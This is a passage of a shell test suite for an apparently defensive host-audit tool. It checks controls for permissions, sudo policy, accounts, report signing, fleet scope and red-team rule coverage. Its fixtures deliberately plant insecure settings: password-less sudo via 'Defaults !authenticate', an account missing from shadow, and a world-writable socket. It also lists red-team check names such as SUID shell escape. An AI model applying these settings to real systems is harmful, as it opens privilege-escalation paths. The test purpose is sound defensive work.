assert_has "$out" "ctl=CTL-AUTH-FAILURES" "the auth log is read"
assert_has "$out" "failed" "the failure count is reported"
out="$(run audit --root "$R" --only hashes)"
assert_has "$out" "ctl=CTL-SHADOW-HASH" "hash strength is evaluated"
assert_has "$out" "MD5" "an MD5 hash is named"
out="$(run audit --root "$R" --only legacy)"
assert_has "$out" "ctl=CTL-SVC-LEGACY" "legacy services are checked"
assert_has "$out" "telnet" "the telnet unit is named"

out="$(run audit --root "$R" --only authlog)"
assert_has "$out" "ctl=CTL-AUTH-UNBLOCKED" "brute force without a blocker is reported"
out="$(run audit --root "$R" --only logging)"
assert_has "$out" "ctl=CTL-AUDITLOG-PERMS" "the audit log mode is checked"
out="$(run audit --root "$R" --only perms -p)"
assert_has "$out" "ctl=CTL-PROVE-WRITABLE" "-p proves writability with a real open()"
assert_has "$out" "open(O_WRONLY) succeeded" "the proof names what it did"
out="$(run audit --root "$R" --only network)"
assert_has "$out" "ctl=CTL-LISTEN" "listeners are evaluated in the fixture"

echo "== home exposure, temp executables, account consistency, sudo noauth"
out="$(run audit --root "$R" --only perms)"
assert_has "$out" "ctl=CTL-HOME-PERMS" "a world-readable home is reported"
assert_has "$out" "ctl=CTL-PERM-LDCONF" "ld.so.conf.d is checked"
out="$(run audit --root "$R" --only ioc)"
assert_has "$out" "ctl=CTL-IOC-EXEC-TMP" "an executable in /tmp is an indicator"
printf 'Defaults !authenticate\n' >> "$R/etc/sudoers"
out="$(run audit --root "$R" --only sudopolicy)"
assert_has "$out" "ctl=CTL-SUDO-NOAUTH" "Defaults !authenticate is CRIT"
grep -v '^Defaults !authenticate' "$R/etc/sudoers" > "$R/etc/sudoers.n" && mv "$R/etc/sudoers.n" "$R/etc/sudoers"
printf 'ghost:x:1234:1234::/home/ghost:/bin/sh\n' >> "$R/etc/passwd"
out="$(run audit --root "$R" --only accounts)"
assert_has "$out" "ctl=CTL-ACCT-CONSISTENCY" "an account without a shadow entry is reported"

echo "== ignore prefixes"
BA2="$FIX/ign.base"; BZ2="$FIX/ign2.base"
run baseline --root "$R" -b "$BA2" >/dev/null
cp "$BA2" "$BZ2"
awk 'BEGIN{OFS="\t"} $1=="f" && $2=="/etc/passwd" {$3="0600:0:0:deadbeef"} {print}' "$BZ2" > "$BZ2.t" && mv "$BZ2.t" "$BZ2"
printf 'ignore=/etc/passwd\n' > "$FIX/ign.policy"
out="$(run diff "$BA2" "$BZ2" --policy "$FIX/ign.policy")"
assert_lacks "$out" "changed between the two baselines" "a policy ignore= line drops the path"
out="$(run diff "$BA2" "$BZ2")"
assert_has "$out" "changed between the two baselines" "without ignore= the change is reported"

echo "== signed report and attest"
REP="$FIX/report.json"
run audit --root "$R" -J -o "$REP" -S s3cret >/dev/null
[ -s "$REP.hmac" ] && pass "sign-report writes a sidecar" || fail "no .hmac sidecar"
out="$(run attest "$REP" --key s3cret)"
assert_has "$out" "ctl=CTL-ATTEST-TAMPERED" "attest checks the MAC"
assert_has "$out" "state=PASS" "an untouched report verifies"
printf ' ' >> "$REP"
out="$(run attest "$REP" --key s3cret)"
assert_has "$out" "MAC mismatch" "an edited report is caught"
out="$(run attest "$FIX/nope.json" --key s3cret)"; rc=$?
assert_rc "$rc" 2 "attesting a missing file exits 2"

echo "== csv, required controls, fleet"
out="$(run audit --root "$R" -F csv)"
assert_has "$out" "control,category,severity,state,level" "CSV has the column header"
assert_has "$out" "CTL-PERM-PASSWD" "CSV carries the control rows"
rows="$(printf '%s\n' "$out" | wc -l | tr -d ' ')"
[ "$rows" -gt 10 ] && pass "CSV emitted $rows rows" || fail "CSV too short ($rows)"
POL3="$FIX/require.policy"
printf 'require=CTL-PERM-PASSWD,CTL-NO-SUCH-CONTROL\n' > "$POL3"
out="$(run audit --root "$R" --only perms --policy "$POL3")"; rc=$?
assert_has "$out" "ctl=CTL-REQUIRED" "require= is enforced"
assert_has "$out" "required but FAIL" "a failing required control says so"
assert_has "$out" "never evaluated" "a required control that was skipped says so"
assert_rc "$rc" 3 "a failed requirement exits 3"
printf 'require=CTL-PERM-SSHD\n' > "$POL3"
out="$(run audit --root "$R" --only perms --policy "$POL3")"
case "$out" in
*"ctl=CTL-REQUIRED sev=INFO state=PASS"*) pass "a satisfied requirement is PASS" ;;
*) fail "satisfied requirement not marked PASS" ;;
esac

FLEETDIR="$FIX/bin"
cat > "$FLEETDIR/ssh" <<'SH'
#!/bin/sh
# stub: answer as a remote host running blueteam
echo "blueteam 1.39.0 mode=audit platform=linux host=fake euid=0 controls=3 pass=1 fail=2 unknown=0 waived=0 crit=1 high=1 med=0 low=0 info=1 index=42/100 coverage=100%"
echo "ctl=CTL-PERM-PASSWD sev=CRIT state=FAIL artifact=/etc/passwd"
echo "ctl=CTL-FIM sev=MED state=FAIL artifact=aide"
echo "ctl=CTL-UID0 sev=INFO state=PASS artifact=/etc/passwd"
SH
chmod +x "$FLEETDIR/ssh"
OLD_PATH="$PATH"; PATH="$FLEETDIR:$PATH"; out="$(run fleet web01)"; PATH="$OLD_PATH"
assert_has "$out" "ctl=CTL-FLEET" "fleet reports the host"
assert_has "$out" "2 fail" "fleet counts the remote failures"
assert_has "$out" "index=42/100" "fleet carries the remote index"
assert_has "$out" "ctl=CTL-FLEET-SUMMARY" "fleet summarises"
rm -f "$FLEETDIR/ssh"

echo "== prometheus exposition and package drift"
out="$(run audit --root "$R" -F prom)"
assert_has "$out" "blueteam_index " "prom exposes the index"
assert_has "$out" 'blueteam_controls{state="FAIL"}' "prom exposes per-state counts"
assert_has "$out" 'blueteam_control{ctl="CTL-PERM-PASSWD"' "prom exposes per-control state"
PB="$FIX/pkg.base"
run baseline --root "$R" -b "$PB" >/dev/null
grep -q "^p	openssh-server" "$PB" && pass "the baseline records installed packages" \
	|| fail "no package family in the baseline"
printf 'Package: telnetd\nVersion: 1.0\n\n' >> "$R/var/lib/dpkg/status"
out="$(run verify --root "$R" -b "$PB")"
assert_has "$out" "ctl=CTL-DRIFT-NEW" "a package installed since the baseline is drift"
assert_has "$out" "telnetd" "the new package is named"
grep -q "^p	telnetd" "$PB" 2>/dev/null || true
awk '!/telnetd/ && !/^Version: 1.0$/' "$R/var/lib/dpkg/status" > "$R/var/lib/dpkg/s.t" && mv "$R/var/lib/dpkg/s.t" "$R/var/lib/dpkg/status"

echo "== redteam-counter controls: sockets, container isolation, platform, hardening perms"
out="$(run audit --root "$R" --only unixsock)"
assert_has "$out" "ctl=CTL-UNIX-SOCK-SUMMARY" "the unix socket inventory runs"
if command -v python3 >/dev/null 2>&1; then
	python3 - "$R/run/test.sock" <<'PY' 2>/dev/null || true
import socket, sys, os
p = sys.argv[1]
if os.path.exists(p):
    os.unlink(p)
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.bind(p)
PY
	chmod 666 "$R/run/test.sock" 2>/dev/null
	out="$(run audit --root "$R" --only unixsock)"
	assert_has "$out" "ctl=CTL-UNIX-SOCK" "a world-writable unix socket is reported"
	assert_has "$out" "world-writable" "the socket evidence says why"
else
	skip "python3 not installed"
fi
out="$(run audit --root "$R" --only perms)"
assert_has "$out" "ctl=CTL-HOSTS-WRITABLE" "a writable /etc/hosts is reported"
assert_has "$out" "ctl=CTL-LOGROTATE-D-PERMS" "a writable logrotate.d is reported"
assert_has "$out" "ctl=CTL-POLKIT-PERMS" "polkit rule permissions are checked"
assert_has "$out" "ctl=CTL-MODPROBE-PERMS" "modprobe.d permissions are checked"
assert_has "$out" "ctl=CTL-PAM-PERMS" "PAM directory permissions are checked"
assert_has "$out" "ctl=CTL-PROFILED-PERMS" "profile.d permissions are checked"
out="$(run audit --root "$R" --only platform)"
assert_has "$out" "ctl=CTL-SIP" "the platform controls are evaluated"
out="$(run audit --root "$R" --only sshd)"
assert_has "$out" "ctl=CTL-ROOT-KEYS" "root's private key modes are checked"
case "$(uname -s)" in
Linux)
	out="$(run audit --root "$R" --only containers)"
	assert_has "$out" "ctl=CTL-CTR-RUNTIME" "container isolation is measured"
	;;
Darwin)
	out="$(run audit --only platform -p)"
	assert_has "$out" "ctl=CTL-SIP" "macOS SIP status is probed under -p"
	;;
esac

echo "== red-team pack coverage"
PACK="$FIX/pack.rules"
cat > "$PACK" <<'PACKEOF'
check SUID-EXEC
title SUID shell escape
end
check CAP-FILE
title file capability
end
check MYSTERY-CHECK
title not covered
end
PACKEOF
out="$(run coverage "$PACK")"
assert_has "$out" "ctl=CTL-COVERAGE-RULE" "a covered check is reported"
assert_has "$out" "answered by CTL-SUID" "the counter control is named"
assert_has "$out" "ctl=CTL-COVERAGE-GAP" "an uncovered check is a gap"
assert_has "$out" "MYSTERY-CHECK" "the gap names the check"
assert_has "$out" "ctl=CTL-COVERAGE-SUMMARY" "coverage summarises"
assert_has "$out" "2/3 checks covered" "the coverage arithmetic is right"
out="$(run coverage "$FIX/nope.rules")"; rc=$?
case "$out" in
*"no such rule pack"*) pass "a missing pack is an error" ;;
*) fail "missing pack not reported" ;;
esac

echo "== fleet scope rails and evidence manifest"
FLEETDIR2="$FIX/bin2"; mkdir -p "$FLEETDIR2"
cat > "$FLEETDIR2/ssh" <<'SH'
#!/bin/sh
echo "blueteam 1.39.0 mode=audit platform=linux host=fake controls=1 pass=1 fail=0 unknown=0 waived=0 crit=0 high=0 med=0 low=0 info=1 index=100/100 coverage=100%"
echo "ctl=CTL-UID0 sev=INFO state=PASS artifact=/etc/passwd"
SH
chmod +x "$FLEETDIR2/ssh"
printf 'scope=web01\ndeny=web09\n' > "$FIX/scope.policy"
OLD_PATH="$PATH"; PATH="$FLEETDIR2:$PATH"
out="$(run fleet web01,web02,web09 --policy "$FIX/scope.policy")"
PATH="$OLD_PATH"
assert_has "$out" "ctl=CTL-FLEET-REFUSED" "an out-of-scope host is refused"
assert_has "$out" "not in scope=" "the refusal says why"
assert_has "$out" "deny= matched" "a denied host is refused"
out="$(run fleet web01)"
assert_has "$out" "ctl=CTL-FLEET" "the in-scope host is still audited"
rm -f "$FLEETDIR2/ssh"
EV2="$FIX/ev2"
run audit --root "$R" --evidence "$EV2" >/dev/null
[ -s "$EV2/manifest.json" ] && pass "evidence writes a manifest" || fail "no manifest.json"
if command -v jq >/dev/null 2>&1; then
	n="$(jq -r '.files | length' "$EV2/manifest.json" 2>/dev/null)"
	[ "${n:-0}" -gt 0 ] && pass "the manifest hashes $n file(s)" || fail "manifest empty"
	sha="$(jq -r '.files[0].sha256' "$EV2/manifest.json" 2>/dev/null | cut -c1-8)"
	[ "${#sha}" -eq 8 ] && pass "the manifest carries sha256 per file" || fail "no sha256 in manifest"
fi

echo "== determinism"
a="$(run audit --root "$R" -q)"
b="$(run audit --root "$R" -q)"
[ "$a" = "$b" ] && pass "two identical runs agree" || fail "output is not deterministic"

echo
printf 'blueteam: %d passed, %d failed, %d skipped\n' "$PASS" "$FAIL" "$SKIP"
[ "$FAIL" -eq 0 ]
